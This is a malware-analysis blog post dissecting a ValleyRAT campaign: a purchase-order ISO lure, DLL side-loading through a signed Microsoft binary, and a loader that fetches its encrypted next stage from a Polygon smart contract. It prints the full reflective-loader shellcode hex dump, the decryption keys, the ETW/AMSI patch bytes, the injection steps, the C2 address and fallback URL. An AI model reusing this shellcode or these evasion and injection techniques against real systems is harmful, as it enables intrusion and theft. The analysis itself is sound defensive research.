---
title: "A Purchase Order, a Microsoft-Signed EXE, and a ValleyRAT Payload Factory on Polygon"
excerpt: "A WhatsApp-delivered purchase-order lure, a Microsoft-signed sideload, and a ValleyRAT loader that retrieves its encrypted next stage from a Polygon smart contract."
date: "2026-12-14"
category: "cybersecurity"
author: "yup.eng"
image: "/blogBanner/brainBanner.png"
---

> **Analyst note up front:** every binary in this post was handled statically and **never executed**. The only live interaction was a set of **read-only** Polygon JSON-RPC queries used to reproduce the loader's contract read and map related contracts. These calls created no transaction and changed no chain state, although the RPC providers could log them. I did not connect to the C2, resolve the fallback domain, or submit the sample to a public sandbox. More on that at the end.

## TL;DR

- A WhatsApp-delivered **ISO** (`Purchase Order (PO)1214.pdf.iso`) contains a **genuinely Microsoft-signed EXE** and a trojanized `VSPMsg.dll`. The signed host is abused for **DLL side-loading**; the DLL starts its malicious logic from `DllMain`.
- The DLL is a compact **first-stage loader** with three single-byte XOR layers, API resolution by hash, an environment-scoring anti-sandbox gate, ETW/AMSI patching, and section-mapping/APC injection.
- Its staging channel uses **EtherHiding**: an HTTPS JSON-RPC `eth_call` reads a hard-coded Polygon smart contract. The result is not a URL — it is the entire encrypted next stage, returned from contract storage without an on-chain transaction.
- Decryption chain: **Salsa20/20 → position-independent shellcode stub → reflective PE32+ load → a ValleyRAT online module**. Its AES-128-CBC config decodes to a character-reversed UTF-16 `|key:value|` string. Recovered C2: **`47.84.22.92:443`** with fallback **`https://shougong9.com/hm.txt`**.
- Following the contract's deployer revealed an **on-chain payload factory**: one bridge-funded wallet deployed **1,847 contracts in about two months**, including **156 contracts in the same ValleyRAT-linked getter family** (150 still populated during analysis). This loader's Salsa20 key does not decrypt the sibling values, which is consistent with per-build keying and limits chain-only analysis.

---

## Initial access and DLL side-loading

The sample arrives as `Purchase Order (PO)1214.pdf.iso`. On Windows, double-clicking it mounts a drive and presents the lure as if it were removable media. Disk images have historically complicated Mark-of-the-Web propagation, but the exact behavior depends on the Windows version and how the image was acquired. The more dependable trick is simpler: with known extensions hidden, the document-like name conceals the final `.exe`. Inside are two files:

| File | Size | Role |
|---|---:|---|
| `Purchase Order (PO)1214.pdf.exe` | 365,640 B | Legitimate Microsoft-signed side-loading host |
| `VSPMsg.dll` | 58,400 B | Trojanized proxy loader (the malware) |

With "hide known extensions" on (the Windows default), `...pdf.exe` reads as a PDF. The user thinks they're opening an invoice; they're launching a signed Microsoft binary.

That signed binary is the trick. On startup it imports two symbols from `VSPMsg.dll`:

```
VSPMsg.dll : SetErrorMessageModule, GetErrorMessageModule
```

Because Windows resolves this bare DLL name from the application's directory, the attacker's `VSPMsg.dll` — sitting next to the EXE — wins. It exports the two required symbols and forwards them to the genuine System32 copy, which it loads explicitly with `LOAD_LIBRARY_SEARCH_SYSTEM32`. The malicious logic does not wait for either export: it begins from **`DllMain` on `DLL_PROCESS_ATTACH`**. The victim is then shown a decoy error claiming that the file is corrupt or incomplete.

A word on signatures, because this is easy to overstate: offline Authenticode verification returns **OK** for the host EXE. The DLL still contains a Microsoft PKCS#7 certificate table, but verification returns **`BAD_DIGEST | BAD_SIGNATURE`**. In other words, the certificate bytes survived the modification; they do not authenticate the malicious DLL.

## Stage 1 loader internals

`VSPMsg.dll` is a PE32+ DLL whose import table is conspicuously bare: some `KERNEL32` heap/loader/timing calls and two `USER32` functions (`GetDC`/`ReleaseDC`). **No `GetProcAddress`. No WinHTTP, no sockets, no `VirtualAlloc`/`CreateThread`.** Everything interesting is resolved at runtime, which is the whole design.

**Three XOR layers.** Config strings are decrypted byte-by-byte onto the stack, each inside the function that uses it, so plaintext never lingers:

| Key | Protects |
|---|---|
| `0x17` | Network/RPC config — `winhttp.dll`, the JSON-RPC template, the three Polygon hosts, `POST`, headers, the `"result":"0x` marker, the hex alphabet |
| `0x93` | Module names loaded at runtime — `kernel32.dll`, `ntdll.dll`, `user32.dll` |
| `0xd8` | The **Polygon contract address** and the **`eth_call` selector** |

**API hashing.** A `GetProcAddress`-by-hash routine walks a module's export directory and returns the function whose name hashes to a constant, keeping WinHTTP, allocation, and thread-creation APIs off any naive IAT/string scan.

**Environment scoring.** The gate is broader than a pair of timing checks. It assigns suspicion points and aborts before network activity when the score reaches two:

| Signal | Threshold | Score |
|---|---:|---:|
| System uptime | Under 5 minutes | +2 |
| Running processes | Fewer than 30 | +2 |
| Physical memory | Under 2 GiB | +1 |
| Logical processors | One or fewer | +1 |
| User idle time | Over 30 minutes | +1 |
| System-drive size | Under 60 GiB | +1 |
| Screen width | Under 800 pixels | +1 |

**ETW and AMSI patching.** The loader makes the first three bytes of `EtwEventWriteFull` (or `EtwEventWrite` as a fallback) return success immediately: `33 c0 c3` (`xor eax,eax; ret`). It then loads `amsi.dll`, locates `AmsiScanBuffer`, searches its first 96 bytes for the instruction that compares the AMSI context magic, and zeros that immediate value. Both patches are applied with `NtProtectVirtualMemory`.

**Mutex and injection.** A global mutex, `Global\\eNEtVf6Dvyth`, prevents duplicate execution. The worker tries `explorer.exe`, `RuntimeBroker.exe`, and `svchost.exe` as injection targets. It creates a section, maps a writable local view and an executable remote view, copies the decrypted stage into the shared section, and creates a suspended remote thread whose initial routine is `RtlExitUserThread`. The payload address is queued as an APC before the thread resumes. This is an early-bird APC pattern implemented with hashed native APIs such as `NtCreateSection`, `NtMapViewOfSection`, `NtCreateThreadEx`, `NtQueueApcThread`, and `NtResumeThread`.

I did not find persistence in this first-stage DLL. Persistence described in related ValleyRAT reporting belongs to a later server-delivered installer, not to the ISO loader analyzed here.

## Payload retrieval from Polygon

Here's the interesting part. The decrypted (XOR `0x17`) network config reassembles into a JSON-RPC template and a fallback list of **legitimate public Polygon RPC providers**:

| # | Host | Path |
|---|---|---|
| 1 | `polygon-bor-rpc.publicnode.com` | `/` |
| 2 | `polygon.gateway.tenderly.co` | `/` |
| 3 | `polygon.api.onfinality.io` | `/public` |

They're tried in order, over **HTTPS/443**, with `User-Agent: Mozilla/5.0`. The contract address and selector come out of the XOR `0xd8` layer:

- **`to`:** `0x735e439b0C4FF005D42a856897Ca7a87a8d5827F`
- **`data`:** `0x2cae8ae4` — a 4-byte, no-argument getter selector

So the request a defender would see on the wire is just this:

```http
POST / HTTP/1.1
Host: polygon-bor-rpc.publicnode.com
User-Agent: Mozilla/5.0
Content-Type: application/json

{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"0x735e439b0C4FF005D42a856897Ca7a87a8d5827F","data":"0x2cae8ae4"},"latest"],"id":1}
```

This is **EtherHiding**: storing attacker-controlled data in a smart contract and reading it at runtime with `eth_call`. The read is simulated by an RPC node, costs the caller no gas, and creates no transaction. Contract data is harder to remove than a file on conventional hosting, but it is not magical infrastructure: defenders can block the contract or RPC request, providers can impose limits, and whether an operator can update the value depends on the contract's design.

The twist in *this* sample: most EtherHiding stores a tiny string (a C2 domain). This getter returns a Solidity `bytes` value whose length word declares **193,745 bytes** — the **entire encrypted next stage lives on-chain**, not a pointer to it. One read gives you the whole implant:

```
result = 0x
  0000…0020                     ← ABI offset (32)
  …00000002f4d1                 ← length = 0x2f4d1 = 193,745 bytes
  0111d33bfc97173b…             ← 193,745 bytes of ciphertext (entropy 7.999)
```

There is a practical failure in this build. At analysis time on 2026-12-14 (around Polygon block **99,035,046** / `0x5e727a6`), I replayed the loader's exact request against its three hard-coded providers. PublicNode and Tenderly returned:

```
call returned result of length 193824 exceeding limit 100000
```

The ABI-framed result is 193,824 bytes: the 193,745-byte value plus its offset, length, and padding. OnFinality returned HTTP 429 during the same check. An uncapped DRPC node returned the complete value. The retrieved ciphertext has SHA-256 `3c5609a58007065c67726008f006c2da9d58e7460b497fe3287b908627f0d40a`.

### Provider limits and build viability

**As configured and tested on 2026-12-14, this sample would fail to retrieve its payload.** The stage-1 loader knows only the Polygon contract; the `shougong9.com` fallback belongs to the later ValleyRAT online module and is unavailable until that module runs. The loader requests the entire blob in one call and, during testing, none of its three providers returned a usable `result` value.

That doesn't mean the *campaign* is broken, and I want to be honest about what I can't see from one sample:

- The **payload remains retrievable** from an uncapped node, so the contract itself still serves the bytes.
- This result applies to **this loader and the provider behavior observed on the analysis date**. Provider limits and availability can change.
- Other loaders may use different RPC lists. The sibling contracts alone do not reveal those loader-side settings.
- The wallet averaged roughly **30 getter deployments per day** across the observed ValleyRAT-linked run; a broken build or stale provider list is plausible at that production rate.

The defensible conclusion is narrower: this specific loader was **stale or broken at analysis time**, while its contract payload remained available through an uncapped RPC node.

## Payload decryption and reflective loading

The on-chain blob is **Salsa20/20**, and the deobfuscation is entirely in the DLL — no guessing required. The decryptor uses the `expand 32-byte k` sigma constants, 10 double-rounds, and a 64-bit block counter. Key and nonce are hard-coded:

```
Salsa20 key   : c17f5c16b25232c368fedd79ab5e433c3a39dae4a0843e626b2ea44a246e6ab5
Salsa20 nonce : 8144bac9bc2b80a8   (counter starts at 0)
```

I rebuilt Salsa20 in a few lines of Python and sanity-checked it against the spec's own vector — `quarterround(1,0,0,0) = (0x08008145, 0x80, 0x10200, 0x20500000)` — before pointing it at the blob. Decryption drops the entropy from 7.999 to 6.028 and yields valid x64 code — a position-independent **loader stub** that begins with `jmp +0x443` over its helper routines. The stub carries an embedded **PE32+ at offset `0x6d1`**:

```
193,745 (on-chain blob)  =  1,745 (shellcode loader)  +  192,000 (embedded PE)
```

(For the record: this corrected an early wrong assumption of mine — that the blob would decrypt straight to an `MZ`. The DLL only proves "a PE gets reflectively mapped," not "the plaintext *is* a PE at offset 0." The PE is carried *inside* the shellcode.)

### Reflective loader stub

The stub is tiny — 1,745 bytes, `sha256 f1b56e55ce2c68af04c839d86a7c7fb8cc6553decab361535b2cf9e5fa0c7872` — and self-contained (no CRT, no imports of its own). Its first bytes are the jump over the helper routines, a standard x64 prologue, and the start of an export-directory parser:

```
0000  e9 43 04 00 00 90 90 90 48 8b c4 48 89 58 08 48   .C......H..H.X.H
0010  89 68 10 48 89 70 18 48 89 78 20 41 56 48 83 ec   .h.H.p.H.x AVH..
0020  20 48 63 41 3c 4c 8b c9 49 8b d8 8b 8c 08 88 00    HcA<L..I.......
0030  00 00 8b ea 85 c9 74 6a 42 83 bc 08 8c 00 00 00   ......tjB.......
```

That helper (at `0x08`) is a `GetProcAddress`-by-hash routine: it parses a module's export directory and hashes each exported name with a rolling `h = h*0xB1 + c`, clears bit 31, and compares to a target constant.

```asm
0021  48 63 41 3c        movsxd rax, [rcx+0x3c]      ; e_lfanew
002b  8b 8c 08 88 00 00  mov   ecx, [rax+rcx+0x88]   ; Export Directory RVA
0050  44 8b 40 20        mov   r8d, [rax+0x20]       ; AddressOfNames
007a  69 c9 b1 00 00 00  imul  ecx, ecx, 0xB1        ; h = h*0xB1
0083  03 c8              add   ecx, eax              ;      + char
008f  0f ba f1 1f        btr   ecx, 0x1f             ; clear bit 31
0093  3b cd              cmp   ecx, ebp              ; == target hash?
```

The loader body then walks the PEB to find `kernel32.dll` by that same hash before resolving `VirtualAlloc`/`VirtualProtect`/`LoadLibraryA` and mapping the embedded PE:

```asm
0465  65 48 8b 00        mov   rax, gs:[rax]         ; PEB (gs:[0x60])
046a  48 8b 48 18        mov   rcx, [rax+0x18]       ; PEB->Ldr
046e  48 8b 51 20        mov   rdx, [rcx+0x20]       ; InLoadOrderModuleList
049f  69 c9 b1 00 00 00  imul  ecx, ecx, 0xB1        ; same x0xB1 hash
04b3  81 f9 20 17 d2 13  cmp   ecx, 0x13d21720       ; == kernel32.dll
```

This is the evidence that the on-chain blob is not inert data: it is an executable, position-independent reflective loader carrying a ValleyRAT module at offset `0x6d1`.

I'll be honest: reversing this stub by hand was the first time in a while I had to reach back for my OSED. EXP-301 drills exactly this material — PEB walks, API hashing, hand-rolled reflective loaders, relocation fix-ups — and I was running on a *vague* memory of it, re-deriving the `gs:[0x60]` → `Ldr` → `InLoadOrderModuleList` offsets from a half-remembered diagram rather than muscle memory. It came back quickly enough once that `imul …, 0xB1` showed up a second time: same hash routine, two call sites, so resolve it once and the rest of the loader falls open.

If you want to follow along at the byte level, here's the whole thing:

<details><summary>Full 1,745-byte shellcode hex dump (click to expand)</summary>
<pre><code>0000  e9 43 04 00 00 90 90 90 48 8b c4 48 89 58 08 48  .C......H..H.X.H
0010  89 68 10 48 89 70 18 48 89 78 20 41 56 48 83 ec  .h.H.p.H.x AVH..
0020  20 48 63 41 3c 4c 8b c9 49 8b d8 8b 8c 08 88 00   HcA&lt;L..I.......
0030  00 00 8b ea 85 c9 74 6a 42 83 bc 08 8c 00 00 00  ......tjB.......
0040  00 74 5f 49 8d 04 09 44 8b 58 18 45 85 db 74 52  .t_I...D.X.E..tR
0050  44 8b 40 20 8b 78 1c 8b 70 24 4d 03 c1 49 03 f9  D.@ .x..p$M..I..
0060  49 03 f1 33 d2 45 85 db 74 38 45 8b 10 4d 03 d1  I..3.E..t8E..M..
0070  33 c9 41 8a 02 4d 8b f2 eb 11 69 c9 b1 00 00 00  3.A..M....i.....
0080  0f be c0 03 c8 49 ff c6 41 8a 06 84 c0 75 eb 0f  .....I..A....u..
0090  ba f1 1f 3b cd 74 28 ff c2 49 83 c0 04 41 3b d3  ...;.t(..I...A;.
00a0  72 c8 33 c0 48 8b 5c 24 30 48 8b 6c 24 38 48 8b  r.3.H.\$0H.l$8H.
00b0  74 24 40 48 8b 7c 24 48 48 83 c4 20 41 5e c3 48  t$@H.|$HH.. A^.H
00c0  85 db 75 0c 0f b7 0c 56 8b 04 8f 49 03 c1 eb d4  ..u....V...I....
00d0  49 8b d2 49 8b c9 ff d3 eb ca cc cc 48 8b c4 48  I..I........H..H
00e0  89 58 08 48 89 68 10 48 89 70 18 4c 89 48 20 57  .X.H.h.H.p.L.H W
00f0  41 54 41 55 41 56 41 57 48 83 ec 20 b8 4d 5a 00  ATAUAVAWH.. .MZ.
0100  00 4d 8b f9 4d 8b e0 48 8b f2 4c 8b e9 66 39 02  .M..M..H..L..f9.
0110  0f 85 fa 02 00 00 48 63 7a 3c 48 03 fa 81 3f 50  ......Hcz&lt;H...?P
0120  45 00 00 0f 85 e7 02 00 00 b8 64 86 00 00 66 39  E.........d...f9
0130  47 04 0f 85 d8 02 00 00 b8 0b 02 00 00 66 39 47  G............f9G
0140  18 0f 85 c9 02 00 00 8b 57 50 33 c9 41 b8 00 30  ........WP3.A..0
0150  00 00 44 8d 49 40 41 ff 55 10 48 8b d8 33 c0 48  ..D.I@A.U.H..3.H
0160  85 db 0f 84 aa 02 00 00 44 8b 47 54 48 8b d6 48  ........D.GTH..H
0170  8b cb 41 ff 55 30 48 63 7b 3c 45 33 db 48 03 fb  ..A.U0Hc{&lt;E3.H..
0180  41 8b eb 66 44 3b 5f 06 73 47 4c 8d b7 18 01 00  A..fD;_.sGL.....
0190  00 45 39 5e fc 74 2c 41 8b 4e fc 48 03 cb 45 39  .E9^.t,A.N.H..E9
01a0  1e 74 10 41 8b 56 04 45 8b 06 48 03 d6 41 ff 55  .t.A.V.E..H..A.U
01b0  30 eb 0d 44 39 5f 38 76 0a 8b 57 38 41 ff 55 28  0..D9_8v..W8A.U(
01c0  45 33 db 0f b7 47 06 ff c5 49 83 c6 28 3b e8 7c  E3...G...I..(;.|
01d0  c0 8b 87 b0 00 00 00 85 c0 0f 84 b2 00 00 00 44  ...............D
01e0  39 9f b4 00 00 00 0f 84 a5 00 00 00 48 8d 14 03  9...........H...
01f0  44 8b 4a 04 8b 0a 41 03 c9 0f 84 92 00 00 00 be  D.J...A.........
0200  00 f0 00 00 bd ff 0f 00 00 41 8b c1 4d 8b c3 48  .........A..M..H
0210  83 e8 08 48 d1 e8 4c 63 d0 85 c0 7e 5f 46 0f b7  ...H..Lc...~_F..
0220  4c 42 08 b9 00 30 00 00 41 0f b7 c1 66 23 c6 66  LB...0..A...f#.f
0230  3b c1 75 13 8b 0a 4c 23 cd 4a 8d 04 0b 48 03 c8  ;.u...L#.J...H..
0240  8b c3 2b 47 30 01 01 46 0f b7 4c 42 08 b9 00 a0  ..+G0..F..LB....
0250  00 00 41 0f b7 c1 66 23 c6 66 3b c1 75 16 8b 0a  ..A...f#.f;.u...
0260  4c 23 cd 4a 8d 04 0b 48 03 c8 48 8b c3 48 2b 47  L#.J...H..H..H+G
0270  30 48 01 01 49 ff c0 4d 3b c2 7c a1 8b 42 04 48  0H..I..M;.|..B.H
0280  03 d0 44 8b 4a 04 8b 0a 41 03 c9 0f 85 78 ff ff  ..D.J...A....x..
0290  ff 8b 87 90 00 00 00 85 c0 0f 84 90 00 00 00 44  ...............D
02a0  39 9f 94 00 00 00 0f 84 83 00 00 00 48 8d 34 03  9...........H.4.
02b0  8b 46 0c 85 c0 74 78 8b c8 48 03 cb 41 ff 55 08  .F...tx..H..A.U.
02c0  45 33 db 48 8b e8 48 85 c0 0f 84 31 01 00 00 8b  E3.H..H....1....
02d0  0e 85 c9 75 03 8b 4e 10 44 8b 7e 10 44 8b f1 4c  ...u..N.D.~.D..L
02e0  03 f3 4c 03 fb eb 30 48 b9 00 00 00 00 00 00 00  ..L...0H........
02f0  80 48 85 c1 74 05 0f b7 d0 eb 07 48 8d 53 02 48  .H..t......H.S.H
0300  03 d0 48 8b cd 41 ff 55 00 49 83 c6 08 49 89 07  ..H..A.U.I...I..
0310  49 83 c7 08 45 33 db 49 8b 06 48 85 c0 75 c8 8b  I...E3.I..H..u..
0320  46 20 48 83 c6 14 85 c0 75 8d 4c 8b 7c 24 68 8b  F H.....u.L.|$h.
0330  87 d0 00 00 00 85 c0 74 39 48 8b 6c 18 18 be 07  .......t9H.l....
0340  00 00 00 4d 8b f3 48 2b f5 48 c1 ee 03 48 85 ed  ...M..H+.H...H..
0350  49 0f 45 f3 48 85 f6 74 19 45 33 c0 48 8b cb 41  I.E.H..t.E3.H..A
0360  8d 50 01 ff 55 00 49 ff c6 48 8d 6d 08 4c 3b f6  .P..U.I..H.m.L;.
0370  75 e7 8b 47 28 48 03 c3 74 0d 4d 8b c4 ba 01 00  u..G(H..t.M.....
0380  00 00 48 8b cb ff d0 33 c0 4d 85 ff 0f 84 ae 00  ..H....3.M......
0390  00 00 4c 8b 74 24 70 4d 85 f6 0f 84 a0 00 00 00  ..L.t$pM........
03a0  8b 8f 88 00 00 00 49 89 06 85 c9 0f 84 8f 00 00  ......I.........
03b0  00 39 87 8c 00 00 00 0f 84 83 00 00 00 48 8d 3c  .9...........H.&lt;
03c0  0b 39 47 18 74 7a 44 8b 67 20 8b 6f 1c 44 8b 7f  .9G.tzD.g .o.D..
03d0  24 4c 03 e3 48 03 eb 4c 03 fb 8b f0 39 47 14 76  $L..H..L....9G.v
03e0  5f 48 8b 54 24 68 8b c6 41 8b 0c 84 48 03 cb 41  _H.T$h..A...H..A
03f0  ff 55 20 85 c0 74 38 ff c6 3b 77 14 72 e3 eb 40  .U ..t8..;w.r..@
0400  8b 57 50 41 b8 00 40 00 00 48 8b cb 41 ff 55 18  .WPA..@..H..A.U.
0410  33 c0 48 8b 5c 24 50 48 8b 6c 24 58 48 8b 74 24  3.H.\$PH.l$XH.t$
0420  60 48 83 c4 20 41 5f 41 5e 41 5d 41 5c 5f c3 8b  `H.. A_A^A]A\_..
0430  c6 41 0f b7 0c 47 8b 44 8d 00 48 03 c3 49 89 06  .A...G.D..H..I..
0440  b8 01 00 00 00 eb cb cc 48 89 5c 24 18 48 89 74  ........H.\$.H.t
0450  24 20 55 57 41 54 41 56 41 57 48 8b ec 48 83 ec  $ UWATAVAWH..H..
0460  70 33 c0 04 60 65 48 8b 00 90 48 8b 48 18 48 8b  p3..`eH...H.H.H.
0470  51 20 eb 4e 0f b7 42 48 4c 8b 42 50 33 c9 d1 e8  Q .N..BHL.BP3...
0480  85 c0 7e 2b 44 8b c8 41 0f b7 00 4d 8d 40 02 66  ..~+D..A...M.@.f
0490  83 f8 61 72 0a 41 ba e0 ff 00 00 66 41 03 c2 69  ..ar.A.....fA..i
04a0  c9 b1 00 00 00 0f b7 c0 03 c8 49 ff c9 75 d8 0f  ..........I..u..
04b0  ba f1 1f 81 f9 20 17 d2 13 0f 84 f9 00 00 00 48  ..... .........H
04c0  8b 12 48 85 d2 75 ad 33 f6 45 33 c0 ba ca 95 64  ..H..u.3.E3....d
04d0  19 48 8b ce e8 2f fb ff ff ba e6 d8 14 52 48 8b  .H.../.......RH.
04e0  ce 4c 8b c0 48 8b f8 48 89 45 c0 e8 18 fb ff ff  .L..H..H.E......
04f0  4c 8b c7 ba 32 ee 9d 29 48 8b ce 48 8b d8 48 89  L...2..)H..H..H.
0500  45 c8 e8 01 fb ff ff 4c 8b c7 ba 39 61 b6 72 48  E......L...9a.rH
0510  8b ce 4c 8b f0 48 89 45 d0 e8 ea fa ff ff 4c 8b  ..L..H.E......L.
0520  c7 ba bf 20 b3 04 48 8b ce 4c 8b f8 48 89 45 d8  ... ..H..L..H.E.
0530  e8 d3 fa ff ff 48 8d 4d 30 c7 45 30 6e 74 64 6c  .....H.M0.E0ntdl
0540  48 89 45 e0 66 c7 45 34 6c 00 ff d3 4c 8b c7 ba  H.E.f.E4l...L...
0550  ab 03 cc 74 48 8b c8 48 8b d8 e8 a9 fa ff ff 4c  ...tH..H.......L
0560  8b c7 ba 32 c6 e0 6d 48 8b cb 48 89 45 e8 e8 95  ...2..mH..H.E...
0570  fa ff ff 48 83 65 38 00 48 8d 1d dd 00 00 00 8b  ...H.e8.H.......
0580  7b 0d 33 f6 48 89 45 f0 48 03 fb 39 73 01 74 53  {.3.H.E.H..9s.tS
0590  44 8b 63 01 8b 53 05 44 8d 4e 04 33 c9 41 b8 00  D.c..S.D.N.3.A..
05a0  10 00 00 4c 03 e3 41 ff d6 4c 8b f0 48 85 c0 75  ...L..A..L..H..u
05b0  10 33 c0 e9 8b 00 00 00 48 8b 72 20 e9 08 ff ff  .3......H.r ....
05c0  ff 44 8b 4b 05 8b 53 09 4c 8b c0 48 8b cf 41 ff  .D.K..S.L..H..A.
05d0  d4 83 f8 ff 74 20 3b 43 05 75 1b 49 8b fe be 01  ....t ;C.u.I....
05e0  00 00 00 80 3b 00 75 1f 48 85 ff 74 3f 4c 8d 43  ....;.u.H..t?L.C
05f0  11 45 33 c9 eb 1d 8b 53 05 41 b8 00 40 00 00 49  .E3....S.A..@..I
0600  8b ce 41 ff d7 eb aa 48 85 ff 74 20 4c 8d 4b 11  ..A....H..t L.K.
0610  45 33 c0 48 8d 45 38 48 8d 4d c0 48 8b d7 48 89  E3.H.E8H.M.H..H.
0620  44 24 20 e8 b4 fa ff ff 4c 8b 7d d8 85 f6 74 0f  D$ .....L.}...t.
0630  8b 53 05 41 b8 00 40 00 00 48 8b cf 41 ff d7 48  .S.A..@..H..A..H
0640  8b 45 38 ff d0 4d 8b dc 49 8b 5b 40 49 8b 73 48  .E8..M..I.[@I.sH
0650  49 8b e3 41 5f 41 5e 41 5c 5f 5d c3 00 00 00 00  I..A_A^A\_].....
0660  00 00 ee 02 00 00 ee 02 00 75 00 00 00 30 00 00  .........u...0..
0670  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00  ................
0680  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00  ................
...   (zero padding to 0x6d1, where the embedded PE begins)</code></pre></details>

From there the stub validates and maps the embedded image — `MZ` / `PE\0\0` / machine `0x8664` / optional-header magic `0x20B`, allocate `SizeOfImage`, copy sections, apply `DIR64`/`HIGHLOW` relocations, resolve imports, and call the entry as `DllMain(…, DLL_PROCESS_ATTACH, …)`. Nothing ever hits disk.

The mapped image is a 192,000-byte native PE32+ compiled on **2026-11-19**. A literal string, `上线模块.dll` ("online module.dll"), helps place it in ValleyRAT's architecture: this is the **online/bootstrap module**, not the final command-rich login module.

### What this recovered module does

The actual capabilities present in this PE are:

- **TCP and UDP C2 transport.** The binary contains `CTcpSocket` and `CUdpSocket` classes and calls `connect`, `send`, `recv`, and event-driven Winsock APIs. This build selects TCP through `t1:1`.
- **Encrypted configuration and communications support.** The config decryptor uses AES-128-CBC, while the networking code imports CNG encryption, hashing, HMAC, and random-number primitives.
- **DNS-over-HTTPS resolution.** Reachable WinHTTP code requests TXT records through Cloudflare, Google, Tencent (`doh.pub`), and AliDNS endpoints.
- **Endpoint override from the registry.** It reads the value `Hello` under `HKCU\Software\Microsoft\Hello`, then tries the equivalent HKLM key. A value containing `p1:` is parsed as replacement C2 configuration. This is a read path, not proof of persistence; the PE does not import a registry-write API.
- **C2-delivered module retrieval.** A network handler accepts a framed payload, copies the body after a 2,633-byte header, and XOR-decodes that body with `0xaa`.
- **In-memory execution of the delivered module.** It creates `Windows\System32\tracerpt.exe` suspended, allocates RWX memory in the child, writes the decoded bytes, redirects the initial thread context, and resumes the thread.
- **Child-process supervision.** It polls the injected `tracerpt.exe` and starts a replacement if the process exits.

Operationally, this PE is a staging implant: its concrete remote-access capability is to receive attacker-supplied code and run it inside a trusted Windows process.

This distinction matters. The recovered Polygon payload is a downloader/launcher for ValleyRAT's next module. It does **not**, by itself, prove that this exact build took screenshots, logged keys, or executed every command found in other ValleyRAT login modules. Recovering that final module would require contacting the live C2, which I deliberately did not do.

## ValleyRAT configuration

The online module does not keep its C2 in clear text. Its config is an **AES-128-CBC** blob in `.data` (magic `0xf14ec0ec`), decrypted through Windows CNG (`BCryptImportKey` → `BCryptDecrypt`) with a key hard-coded in `.rdata`. The key is stored as two byte-reversed qwords, which cost me a pass until I noticed the halves were swapped:

```
AES-128 key : c37f14a8529de13b6af825d40eb74891
```

The plaintext is UTF-16LE **and stored character-reversed**. You can watch the trick in the raw bytes: the update URL sits in the decrypted config as `txt.mh/moc.9gnoguohs//:sptth`, which only becomes `https://shougong9.com/hm.txt` once you read every character backwards. Un-reverse the whole thing and the configuration falls out as `|key:value|` pairs:

```
|p1:47.84.22.92|o1:443|t1:1|p2:|o2:|t2:1|p3:|o3:|t3:1|dd:1|cl:1|fz:默认|bb:1.0|bz:ws
|jp:1|bh:0|ll:0|dl:1|sh:0|kl:0|bd:0|ur:https://shougong9.com/hm.txt
|ps:3f7ac1852d9e46b071f308ad5ce92467b81a934fd2607ec538a9158b4cd702f6|
```

| Field | Value | Meaning |
|---|---|---|
| `p1`/`o1`/`t1` | `47.84.22.92` / `443` / `1` | Primary C2 host / port / type (`1` = TCP) |
| `ur` | `https://shougong9.com/hm.txt` | Fallback server-list URL |
| `fz` | `默认` ("default") | Group label |
| `ps` | `3f7ac1…02f6` | 32-byte transport/HMAC secret in related ValleyRAT builds |
| `bb` / `bz` | `1.0` / `ws` | Build version / operator remark |

The `t1:1` flag, field schema, reversed UTF-16 storage, fallback URL, and exact `ps` value line up with public ValleyRAT reporting. ADAMnetworks traced that same `ps` value into the HMAC key schedule of related builds rather than treating it as a bot identifier.

### Capability boundary

I found **no screenshot, keylogging, clipboard-capture, or event-log-clearing implementation in this 192,000-byte PE**. The expected API surfaces are absent: there is no GDI capture path, DirectInput import, clipboard API set, or `ClearEventLog` call. This module instead receives a later payload from C2 and launches it inside `tracerpt.exe`.

[ADAMnetworks' October 2026 investigation](https://adamnet.works/blog/valleyrat-signed-profiler-and-19-byte-text-file/) recovered that campaign's later login module and found the broader RAT command set there. I did not retrieve the equivalent module for this sample because doing so would require a live C2 connection. Those later-stage capabilities therefore remain comparison context, not findings attributed to this PE.

The direct lineage evidence is still strong: the same signed Microsoft profiler, the same sideloaded DLL name and exports, the same reversed config schema, the same `shougong9.com/hm.txt` fallback, and the exact same 32-byte `ps` secret.

### Comparison with the October VSPerf campaign

The two investigations land in the same ValleyRAT lineage but capture different delivery generations:

| Aspect | This sample | ADAMnetworks, October 2026 |
|---|---|---|
| Lure | Purchase-order ISO delivered through WhatsApp | Tax-themed ISOs hosted in Alibaba Cloud buckets |
| Signed host | VSPerf 17.0.36015.10 | The same VSPerf version |
| First-stage wrapper | Polygon `eth_call` → Salsa20 → reflective loader | Embedded custom decoder → modified XTEA → XOR → LZ4 |
| Retrieved module | 192,000-byte online/bootstrap module | 357,376-byte login module |
| First injection | Section mapping and APC into Explorer, Runtime Broker, or Service Host | Section mapping and APC into Explorer |
| Primary C2 | `47.84.22.92:443` | `8.210.231.207:9090` in the documented October build |
| Shared lineage | Same fallback URL, config format, and 32-byte `ps` secret | Same fallback URL, config format, and 32-byte `ps` secret |
| Persistence | Not observed in the recovered loader or online module | A later server-delivered installer created a Run key or scheduled task |

The meaningful change is the outer delivery layer. The October campaign carried its RAT inside the DLL; this December sample moved the next module into Polygon contract storage while retaining the signed host and ValleyRAT configuration lineage.

## Infrastructure observations

With a C2 and a contract in hand, I used registration data, third-party datasets, and read-only chain queries. No C2 connection was made.

- **C2 `47.84.22.92:443`** → AS45102, an **Alibaba Cloud Singapore** hosting range, with no reverse DNS observed.
- **`shougong9.com`** → registrar **GMO/Onamae.com**, created **2026-07-22**, using `a2.share-dns.com` and `b2.share-dns.net`. The fallback domain predates this sample by about five months.
- **The contract** `0x735e…827F` → a 2,069-byte unverified Solidity contract, 0 POL balance, created **2026-12-01** for about **$0.01** in gas. Polygonscan notes **157 contracts share its exact bytecode** — a reused kit.
- **The deployer** `0x15c9a9dB55d772D992A98eC1D7ac89659c01763D` → funded on **2026-10-14 through Relay Router V3**, which obscures a simple exchange-to-wallet provenance trail. It had **1,913 transactions**, remained active on the analysis date, and its latest 25 transactions were all contract creations.

That last detail is what turned a single-sample writeup into a campaign one.

## Contract-factory mapping

An EOA's contract addresses are deterministic — `keccak256(rlp([deployer, nonce]))[12:]`. So I didn't need any paid "list transactions" API: I derived every address this wallet could have created and confirmed each with a read-only `eth_getCode`. (I implemented Keccak-256 from scratch — Python's `hashlib.sha3_256` is NIST SHA-3, not Ethereum's Keccak — and self-tested it against the known contract at nonce 1443 before trusting a single result.)

